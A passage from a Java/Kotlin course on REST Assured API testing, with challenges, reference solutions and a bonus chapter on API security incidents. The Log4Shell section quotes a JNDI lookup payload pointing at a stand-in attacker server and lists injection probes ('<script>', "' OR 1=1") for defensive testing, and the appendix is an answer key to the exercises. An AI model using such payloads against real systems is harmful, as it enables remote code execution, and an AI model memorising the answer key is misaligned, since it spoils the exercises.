Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

class LoggingDemoSpec : FunSpec({
    test("an empty post shows request and response on failure") {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Logs",
                       "email" to "qa.logs.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }

        Given {
            log().ifValidationFails()
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            auth().oauth2(token)
            body(mapOf("body" to "   "))
        } When {
            post("/posts")
        } Then {
            statusCode(201)   // wrong expectation on purpose: the API answers 422
        }
    }
})

```

```text
└─ LoggingDemoSpec
Request method:	POST
Request URI:	https://apps.qualiadept.eu/hapifyme/api/v1/posts
Headers:	{Content-Type=application/json, Authorization=Bearer eyJhbGciOiJIUzI1NiJ9.u340n1.sig}
Body:		{"body":"   "}

HTTP 422
{"success":false,"status":422,"message":"Post text or image is required"}

   ├─ an empty post shows request and response on failure ✘ 1 expectation failed.
Expected status code <201> but was <422>.

Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

From the log you can immediately see everything you need for a bug report: the method, the address, the headers, the body sent, the code received and the server's message (`Post text or image is required`). In this case it isn't a bug, it's a wrong test: the server correctly rejected an empty text.

> 💡 Did you know? The log also shows the `Authorization` header with the token. On a public CI server, this means anyone who sees the log can use the token. REST Assured lets you hide certain headers from the log (`LogConfig.blacklistHeader("Authorization")`); use this option in any real project.

### 6.6 The test matrix for one endpoint

How do you know you have tested an endpoint "enough"? Use a matrix with the categories below. Each category answers a different question.

![Fig. 13 — Test matrix for one endpoint: POST /posts](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig13_test_matrix.png)

*Fig. 13 — Test matrix for one endpoint: POST /posts:*

- **Positive:** does it work with good data?
- **Validation and authentication:** does it correctly reject bad data and requests without a token?
- **Authorisation:** does it stop you from changing other people's resources?
- **Contract, performance, data:** does the response have the promised shape, arrive on time, and does the test leave no garbage behind?
- **The last column** shows the test in this session that covers each category.

### 6.7 The QualiAdept Decision Matrix

| Situation | Use | Avoid |
|---|---|---|
| you check 1–3 fields of a response | `body("path", matcher)` | mapping everything into an object |
| you work a lot with a response, compare it or pass it on | record / data class + `getObject` | repeated long paths |
| you want to catch any change of shape | JSON Schema in `src/test/resources` | assertions on every field |
| you need a value for the next step | `extract().path(...)` / `Extract { }` | parsing `asString()` by hand |
| the same settings in many tests | `RequestSpecBuilder` / `ResponseSpecBuilder` | copy-pasting `baseUri` and the token |
| many negative cases on the same endpoint | `@ParameterizedTest` / `withData` | one test method per case |
| time checks | percentiles over several requests, separate tag | a strict threshold on a single request |
| test data | a new user + clean-up in `@AfterEach` | shared accounts, data left behind |

### 6.8 The Tester's Eye & AI Guardrails

AI assistants write REST Assured tests very quickly. They also very often write them wrong, in ways that get past a superficial review. Here is what to check in any generated API test:

1. **The test only checks `statusCode(200)`.** An endpoint that returns `200` with an empty body or with `success: false` passes. Ask for at least one assertion on the content.
2. **The token or the password are hard-coded.** Move them to environment variables before the commit.
3. **The test depends on data that "happens" to exist** (the post with id `42`, the user `test@test.com`). Tomorrow it is gone and the test fails. Ask for data created by the test.
4. **The clean-up is missing.** Every run leaves new posts and accounts behind. Check that there is an `@AfterEach` / `afterTest`.
5. **The error messages are made up.** The AI "guesses" plausible texts (`"Token is invalid"`), but the server says something else (`"Unauthorized: Invalid or expired token"`). Always compare with a real response.
6. **REST Assured methods that don't exist**, or that were removed in 7.0. If the IDE can't find them, don't "fix" them with random imports: look them up in the official documentation.
7. **The time threshold is set "so it passes"** (`lessThan(60000L)`). A threshold that can't fail checks nothing.

#### 🧪 Reflection exercise

Take the matrix in Fig. 13 and fill it in for `PUT /posts/{id}`. What tests would you add compared with `POST /posts`? (Hint: we observed live `403` when editing someone else's post, `404` for a non-existent id and `422` for an empty text.)


---

### ⚡ Mini-Lab Ch. 6: API SLA Evaluator (evaluateSla)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch6"
  :title="jvm_s6_ch6_title"
  :description="jvm_s6_ch6_description"
  :initial-java="jvm_s6_ch6_initialJava"
  :initial-kotlin="jvm_s6_ch6_initialKotlin"
  :java-solution="jvm_s6_ch6_javaSolution"
  :kotlin-solution="jvm_s6_ch6_kotlinSolution"
  :hint="jvm_s6_ch6_hint"
  :test-cases="jvm_s6_ch6_tests"
/>

---

## **Chapter 7: Hands-on lab – challenges in Java and Kotlin 💻**

**🧠 Perspective**

All the challenges below are also in the interactive lab on the LMS (the "Java vs. Kotlin" component), with the same IDs, so you can save your progress. Each one is solved twice: once in Java, once in Kotlin. You get the starter code, the test table and a hint. The full solutions are in the Appendix. All of them were run on real Java 21 and Kotlin 2.0.21, then checked with the LMS test engine.

The challenges practise the logic you write every day around an API test, without the network: checking an authentication header, extracting a field from a JSON response, checking an SLA on a list of times and comparing a status code received as text.

For each challenge you have two tasks:

1. **Implement the function** until all the tests in the table pass.
2. **Write the test suite** in the session's Maven project: a JUnit 5 class in Java and a Kotest spec in Kotlin, with a parametrised test (`@CsvSource` / `withData`) containing exactly the rows of the table. The session's source code archive already contains these suites, so you can check yourself.

> 💡 Did you know? The interactive compiler on the LMS runs a subset of Java and Kotlin in the browser. That is why the challenge functions take and return only simple types (`int`, `String`, lists of numbers). The code is, however, perfectly valid Java and Kotlin, which you can copy straight into IntelliJ.

### Challenge 1: Is the Authorization Header Correct?

**Scenario:** A RestAssured test got 401 Unauthorized from the hapifyMe API, although the token was valid. The cause: the header was sent as "bearer&lt;token&gt;", without a space. You write a helper that checks the header before .header("Authorization", ...).

**Difficulty:** easy · **Concepts:** the Authorization header · the Bearer scheme · startsWith / substring / trim · null safety  
**Course material:** Session 6 – RestAssured: authentication and headers

<JavaKotlinCompiler
  challenge-id="jvm-s6-c1"
  :title="jvm_s6_c1_title"
  :description="jvm_s6_c1_description"
  :initial-java="jvm_s6_c1_initialJava"
  :initial-kotlin="jvm_s6_c1_initialKotlin"
  :java-solution="jvm_s6_c1_javaSolution"
  :kotlin-solution="jvm_s6_c1_kotlinSolution"
  :hint="jvm_s6_c1_hint"
  :test-cases="jvm_s6_c1_tests"
/>

---

### Challenge 2: Extract a Text Field from the JSON Response

**Scenario:** To understand what RestAssured does behind the scenes, you extract the email from the POST /users response by hand. You will quickly see why, in the framework, you leave this job to a deserialisation library.

**Difficulty:** advanced · **Concepts:** the structure of a JSON response · split and indexing · null when the field is missing · why we still use Jackson / kotlinx.serialization  
**Course material:** Session 6 – Serialisation and deserialisation (Jackson / Gson / Kotlinx Serialization)

<JavaKotlinCompiler
  challenge-id="jvm-s6-c2"
  :title="jvm_s6_c2_title"
  :description="jvm_s6_c2_description"
  :initial-java="jvm_s6_c2_initialJava"
  :initial-kotlin="jvm_s6_c2_initialKotlin"
  :java-solution="jvm_s6_c2_javaSolution"
  :kotlin-solution="jvm_s6_c2_kotlinSolution"
  :hint="jvm_s6_c2_hint"
  :test-cases="jvm_s6_c2_tests"
/>

---

### Challenge 3: Do All Responses Meet the SLA?

**Scenario:** The light performance test sends 10 GET /posts requests to the hapifyMe API and checks each one with time(lessThanOrEqualTo(800L)). One day, because of a wrong filter, the list of times ended up empty and the test reported “everything within SLA”.

**Difficulty:** medium · **Concepts:** response-time SLA · vacuous truth on an empty list · loop with early return  
**Course material:** Session 6 – Validating response times (SLA)

<JavaKotlinCompiler
  challenge-id="jvm-s6-c3"
  :title="jvm_s6_c3_title"
  :description="jvm_s6_c3_description"
  :initial-java="jvm_s6_c3_initialJava"
  :initial-kotlin="jvm_s6_c3_initialKotlin"
  :java-solution="jvm_s6_c3_javaSolution"
  :kotlin-solution="jvm_s6_c3_kotlinSolution"
  :hint="jvm_s6_c3_hint"
  :test-cases="jvm_s6_c3_tests"
/>

---

### Challenge 4: Does the Status Code Match the Expectation?

**Scenario:** In the API tests' data file some cases require exactly 201 Created, while others accept any client error (4xx). Instead of writing two kinds of assertion, you build a single helper that understands both forms.

**Difficulty:** medium · **Concepts:** HTTP status families (2xx, 4xx) · statusCode(201) vs. statusCode(anyOf(...)) · String comparison · substring  
**Course material:** Session 6 – Validating status codes

<JavaKotlinCompiler
  challenge-id="jvm-s6-c4"
  :title="jvm_s6_c4_title"
  :description="jvm_s6_c4_description"
  :initial-java="jvm_s6_c4_initialJava"
  :initial-kotlin="jvm_s6_c4_initialKotlin"
  :java-solution="jvm_s6_c4_javaSolution"
  :kotlin-solution="jvm_s6_c4_kotlinSolution"
  :hint="jvm_s6_c4_hint"
  :test-cases="jvm_s6_c4_tests"
/>

---

### 7.2 Challenge 2: Extract a Text Field from the JSON Response

**Difficulty:** advanced · **Concepts:** the structure of a JSON response, split and indexing, null when the field is missing, why we still use Jackson / kotlinx.serialization · **On the LMS:** `jvm-s6-c2`

**Scenario.** To understand what RestAssured does behind the scenes, you extract the email from the POST /users response by hand. You will quickly see why, in the framework, you leave this job to a deserialisation library.

**Task.** Implement extractJsonString(json, field) for a compact JSON (no spaces), e.g. {"id":7,"email":"ana@qualiadept.eu","role":"admin"}. Return the text value of the requested field (without quotes) or null if the text field is missing. It is exactly what jsonPath().getString("email") does in RestAssured, done by hand.

**Starter code – Java:**

```java
public class JsonField {
    // {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; missing field -> null
    public static String extractJsonString(String json, String field) {
        // TODO: build the key "\"field\":\"", use split and check the size of the result
        return null;
    }

    public static void main(String[] args) {
        String body = "{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}";
        System.out.println("email = " + extractJsonString(body, "email"));
    }
}
```

**Starter code – Kotlin:**

```kotlin
// {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; missing field -> null
fun extractJsonString(json: String, field: String): String? {
    // TODO: build the key "\"field\":\"", use split and check parts.size
    return null
}

fun main() {
    val body = "{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}"
    val email = extractJsonString(body, "email")
    println("email = $email")
}
```

**Verification tests:**

| Test | Call | Expected result |
|---|---|---|
| Extracts the email | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}", "email")` | `ana@qualiadept.eu` |
| Extracts the last field | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}", "role")` | `admin` |
| Missing field: null | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\"}", "token")` | `null` |
| Numeric (non-text) field: null | `extractJsonString("{\"id\":7,\"email\":\"ana@qualiadept.eu\"}", "id")` | `null` |
| Empty text value | `extractJsonString("{\"token\":\"\",\"type\":\"Bearer\"}", "token")` | "" (empty string) |

> 💡 Hint. The key to look for is "\"" + field + "\":\"". Split the JSON with split(key): if the result has fewer than 2 pieces, the field is missing (return null). Otherwise the value is the second piece, cut at the first quote: parts[1].split("\"")[0]. In Java use var parts = ...

### 7.3 Challenge 3: Do All Responses Meet the SLA?

**Difficulty:** medium · **Concepts:** response-time SLA, vacuous truth on an empty list, loop with early return · **On the LMS:** `jvm-s6-c3`

**Scenario.** The light performance test sends 10 GET /posts requests to the hapifyMe API and checks each one with time(lessThanOrEqualTo(800L)). One day, because of a wrong filter, the list of times ended up empty and the test reported “everything within SLA”.

**Task.** Implement allWithinSla(timesMs, slaMs) that returns true only if the list is NOT empty and every response time is less than or equal to slaMs. An empty list means “we measured nothing”, so the result is false.

**Starter code – Java:**

```java
import java.util.List;

public class SlaGuard {
    // true only if the list is not empty and every time is <= slaMs
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        // TODO: BUG – for an empty list the function answers true
        return true;
    }

    public static void main(String[] args) {
        System.out.println(allWithinSla(List.of(120, 640, 800), 800));
        System.out.println(allWithinSla(List.of(), 800));
    }
}
```

**Starter code – Kotlin:**

```kotlin
// true only if the list is not empty and every time is <= slaMs
fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    // TODO: BUG – for an empty list the function answers true
    return true
}

fun main() {
    println(allWithinSla(listOf(120, 640, 800), 800))
    println(allWithinSla(listOf(), 800))
}
```

**Verification tests:**

| Test | Call | Expected result |
|---|---|---|
| All times within the SLA | `allWithinSla([120, 640, 800], 800)` | `true` |
| A single time above the SLA breaks it | `allWithinSla([120, 801, 300], 800)` | `false` |
| Empty list: false (we measured nothing) | `allWithinSla([], 800)` | `false` |
| A single time, exactly at the limit | `allWithinSla([800], 800)` | `true` |
| The last time is the slow one | `allWithinSla([10, 20, 3000], 2000)` | `false` |

> 💡 Hint. Handle the empty list first (return false). Then walk the times: at the first time greater than slaMs return false; if the loop finishes, return true.

### 7.4 Challenge 4: Does the Status Code Match the Expectation?

**Difficulty:** medium · **Concepts:** HTTP status families (2xx, 4xx), statusCode(201) vs. statusCode(anyOf(...)), String comparison, substring · **On the LMS:** `jvm-s6-c4`

**Scenario.** In the API tests' data file some cases require exactly 201 Created, while others accept any client error (4xx). Instead of writing two kinds of assertion, you build a single helper that understands both forms.

**Task.** Implement statusMatches(expected, actual). expected is either an exact code ("201") or a family ("2xx", "4xx", "5xx"). Return true if actual (an int) matches: for an exact code the values must be identical; for a family the first digit of actual must equal the first digit of expected.

**Starter code – Java:**

```java
public class StatusExpectation {
    // "201" = exact code; "2xx" / "4xx" / "5xx" = family
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        // TODO: handle families of the form "4xx" as well
        return expected.equals(actualText);
    }

    public static void main(String[] args) {
        System.out.println(statusMatches("201", 201));
        System.out.println(statusMatches("4xx", 404));
    }
}
```

**Starter code – Kotlin:**

```kotlin
// "201" = exact code; "2xx" / "4xx" / "5xx" = family
fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    // TODO: handle families of the form "4xx" as well
    return expected == actualText
}

fun main() {
    println(statusMatches("201", 201))
    println(statusMatches("4xx", 404))
}
```

**Verification tests:**

| Test | Call | Expected result |
|---|---|---|
| Exact code 201 | `statusMatches("201", 201)` | `true` |
| Wrong exact code: 200 instead of 201 | `statusMatches("201", 200)` | `false` |
| The 4xx family accepts 404 | `statusMatches("4xx", 404)` | `true` |
| The 4xx family accepts 422 | `statusMatches("4xx", 422)` | `true` |
| The 2xx family rejects 500 | `statusMatches("2xx", 500)` | `false` |
| The 5xx family accepts 503 | `statusMatches("5xx", 503)` | `true` |

> 💡 Hint. Turn actual into text with "" + actual. If expected.endsWith("xx"), compare the first characters with substring(0, 1); otherwise compare the whole texts (equals in Java, == in Kotlin).

## **Chapter 8: Recap, conclusions and the practical mission 🎯**

**🧠 Perspective**

You went from tests that check isolated functions to tests that talk to a real server, authenticate, create data, check it and clean up. In Session 7 we climb another level of the pyramid, to the graphical interface, with the Page Object Model in Selenium and Playwright. Many of the UI tests you will write will prepare their data exactly through the API, with what you learned today: you create the user and the post through REST Assured, then check in the browser only what the user sees.

### 8.1 Recap

| Concept | ☕ Java (REST Assured) | 🟣 Kotlin (`kotlin-extensions`) | Key idea |
|---|---|---|---|
| Test structure | `given().when().then()` | `Given { } When { } Then { }` | request → action → check |
| Status code | `.statusCode(201)` | `statusCode(201)` | check the message too on errors |
| Body field | `.body("data.id", notNullValue())` | `body("data.id", notNullValue())` | GPath paths + Hamcrest matchers |
| Token | `.auth().oauth2(token)` | `auth().oauth2(token)` | `Authorization: Bearer …`, with a space |
| Value for the next step | `.extract().path("data.token")` | `Extract { path("data.token") }` | you link requests together |
| Shared settings | `RequestSpecBuilder`, `ResponseSpecBuilder` | `object HapifySpecs` | a single place to change |
| JSON → object | `getObject("data", Post.class)` + record | `getObject("data", Post::class.java)` + data class | `ignoreUnknown`, otherwise tests fail on new fields |
| Contract | `matchesJsonSchemaInClasspath(...)` | the same | the shape of the whole response |
| Time | `.time(lessThanOrEqualTo(800L))` | `time(lessThanOrEqualTo(800L))` | percentiles, not a single request |
| Test data | `@BeforeEach` + `@AfterEach` | `beforeTest { }` + `afterTest { }` | a new user, guaranteed clean-up |
| Debugging | `log().ifValidationFails()` | the same | hide `Authorization` in logs |

### 8.2 Conclusions

1. **Business rules are tested most efficiently at the API level:** fast, stable, without a browser.
2. **`given / when / then` is the same pattern** in Java and in Kotlin; only the syntax differs (`when` is a reserved word in Kotlin).
3. **Negative tests matter as much as positive ones.** `401` and `403` are not interchangeable.
4. **Specifications remove duplication** and turn an environment change into a one-line edit.
5. **Records and data classes make tests typed,** but strict mapping fails on any new field: choose consciously between tolerance and contract.
6. **JSON Schema checks the shape** of the whole response and gives precise error messages.
7. **The SLA is checked on several requests, with percentiles;** the first "cold" request is slower.
8. **An API test creates its own data and cleans up.** Otherwise it breaks your colleagues' tests.

### 8.3 The practical mission

In the `qualiadept-java-kotlin-for-testing` project (the session archive), against the hapifyMe API:

1. **Write `PostUpdateTest`** (Java, JUnit 5) for `PUT /posts/{id}` with:
   - a positive test that checks `data.body` and `data.is_edited = true`;
   - a `@ParameterizedTest` for the negative cases observed live: someone else's post (`403`), a non-existent id (`404`), an empty text (`422`), each with the exact message;
   - clean-up in `@AfterEach`.
2. **Write `PostUpdateSpec`** (Kotlin, Kotest) with the same cases, using `withData` and `HapifySpecs`.
3. **Add a schema** `schemas/me.json` for the `GET /auth/me` response, with `additionalProperties: false` on the `user` object, and a test that uses it. Check what happens if you remove a field from the schema.
4. **Move all the time tests** under the `sla` tag and run them separately: `mvn test -Dgroups=sla` for Java, `-Dkotest.tags=Sla` for Kotlin. Add a warm-up request in `@BeforeAll`.
5. **Security bonus:** send to `POST /posts` a body with fields the client shouldn't be able to set (`"likes_count": 999`, `"is_pinned": true`) and check in the response that the server ignored them. Write the result in `README.md`, as a test observation.

## **Bonus Chapter: Three incidents that went through APIs 📚**

**🧠 Perspective**

All three stories below started with a seemingly harmless HTTP request: a header, a few parameters, an e-mail address. None of them was a "UI" bug. All of them can be tested with exactly the tools from this session: deliberately malformed requests and checks on what the server answers.

### B.1 Log4Shell: a header that executed code (December 2021)

On 9 December 2021 a vulnerability became public in **Log4j 2**, the most widely used logging library in the Java world: **CVE-2021-44228**, known as **Log4Shell**. It had been reported privately to the Apache team at the end of November 2021 by a security researcher from Alibaba Cloud. It received the maximum severity score, 10 out of 10.

The mechanism was almost unbelievably simple. Log4j interpreted "lookups" of the form `${...}` in the logged messages, including JNDI lookups, which could load and run code from an external server. Any application that logged a text coming from the user (a `User-Agent` header, a user name, a chat message) could be made to run code by sending a text such as `${jndi:ldap://attacker-server/...}`. The first exploits were observed even through the chat of the game Minecraft. Versions 2.0-beta9 to 2.14.1 were affected. The fix came in several stages (2.15.0, then 2.16.0 and 2.17.x), because the first fixes turned out to be incomplete.

![Photo 5 — Server racks in a data centre: Log4j was running on practically all of them](/images/sessions/java-kotlin-for-testing/photos/jk_s6_server_racks.jpg)

*Photo 5 — Server racks in a data centre: Log4j was running on practically all of them. Source: Carl Lender, Wikimedia Commons, licence CC BY 2.0*

**The lesson for the tester:** every value the client sends ends up somewhere on the server (in logs, in the database, in e-mails). API tests must also send "hostile" data, not just valid data: very long headers, special characters, strings like `${...}`, `<script>`, `' OR 1=1`. Not to "break" the application, but to check that the server treats them as ordinary text.

### B.2 Spring4Shell: parameters that went where they shouldn't (March 2022)

At the end of March 2022, **CVE-2022-22965**, nicknamed **Spring4Shell**, was published in the Spring Framework, the most popular framework for Java web applications. Spring has a very convenient feature, **data binding**: the parameters of an HTTP request are copied automatically into the fields of a Java object, by name. The vulnerability made it possible, through specially crafted parameter names, to reach from the object into the server's internal classes (through `class.module.classLoader…`) and, in certain configurations (Java 9 or newer, the application deployed as a WAR on Tomcat), to write an executable file on the server. The fixes came out on 31 March 2022, in Spring Framework 5.3.18 and 5.2.20.

**The lesson for the tester:** automatically mapping the request onto objects (exactly what Jackson does in Chapter 5, the other way round) means the server may accept fields nobody thought about. The "everyday" version of this problem is called **mass assignment**: you send `"role": "admin"` or `"likes_count": 999` in a request and check whether the server takes them into account. That is exactly the bonus in the practical mission.

### B.3 Twitter: the endpoint that confirmed who owned an e-mail address (2022)

In January 2022, a researcher reported through Twitter's bug bounty programme a problem introduced by an update from June 2021: if you sent a certain endpoint an e-mail address or a phone number, the response told you whether an account was associated with it and which one, even if the user had set their privacy options not to allow this. Twitter fixed the problem, but in July 2022 a database with the information of about **5.4 million accounts**, collected through this method, appeared for sale. On 5 August 2022, Twitter publicly confirmed the incident.

![Photo 6 — Twitter's headquarters in San Francisco](/images/sessions/java-kotlin-for-testing/photos/jk_s6_twitter_hq.jpg)

*Photo 6 — Twitter's headquarters in San Francisco. Source: Runner1928, Wikimedia Commons, licence CC BY-SA 4.0*

**The lesson for the tester:** it is the same kind of problem we discussed with `409 – Email already in use` (user enumeration), only at a large scale and combined with personal data. A good API test doesn't only check "does it answer correctly?", but also "does it answer too much?": what can someone learn by automatically sending thousands of requests with different data and comparing the responses (or their response times)?

## **Appendix: Solutions to the challenges 🔑**

The solutions below are the reference ones from the LMS lab. They passed all the tests in the tables on real Java 21 and Kotlin 2.0.21 and in the LMS test engine.

### Challenge 1: Is the Authorization Header Correct?

**Solution – Java:**

```java
public class AuthHeader {
    public static boolean isValidBearerHeader(String header) {
        if (header == null || !header.startsWith("Bearer ")) {
            return false;
        }
        String token = header.substring(7).trim();
        return !token.equals("");
    }
}
```

**Solution – Kotlin:**

```kotlin
fun isValidBearerHeader(header: String?): Boolean {
    if (header == null || !header.startsWith("Bearer ")) {
        return false
    }
    val token = header.substring(7).trim()
    return token != ""
}
```

### Challenge 2: Extract a Text Field from the JSON Response

**Solution – Java:**

```java
public class JsonField {
    public static String extractJsonString(String json, String field) {
        String key = "\"" + field + "\":\"";
        var parts = json.split(key);
        if (parts.length < 2) {
            return null;
        }
        return parts[1].split("\"")[0];
    }
}
```

**Solution – Kotlin:**

```kotlin
fun extractJsonString(json: String, field: String): String? {
    val key = "\"" + field + "\":\""
    val parts = json.split(key)
    if (parts.size < 2) {
        return null
    }
    return parts[1].split("\"")[0]
}
```

### Challenge 3: Do All Responses Meet the SLA?

**Solution – Java:**

```java
import java.util.List;

public class SlaGuard {
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        if (timesMs.size() == 0) {
            return false;
        }
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        return true;
    }
}
```

**Solution – Kotlin:**

```kotlin
fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    if (timesMs.size == 0) {
        return false
    }
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    return true
}
```

### Challenge 4: Does the Status Code Match the Expectation?

**Solution – Java:**

```java
public class StatusExpectation {
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        if (expected.endsWith("xx")) {
            return actualText.substring(0, 1).equals(expected.substring(0, 1));
        }
        return expected.equals(actualText);
    }
}
```

**Solution – Kotlin:**

```kotlin
fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    if (expected.endsWith("xx")) {
        return actualText.substring(0, 1) == expected.substring(0, 1)
    }
    return expected == actualText
}
```
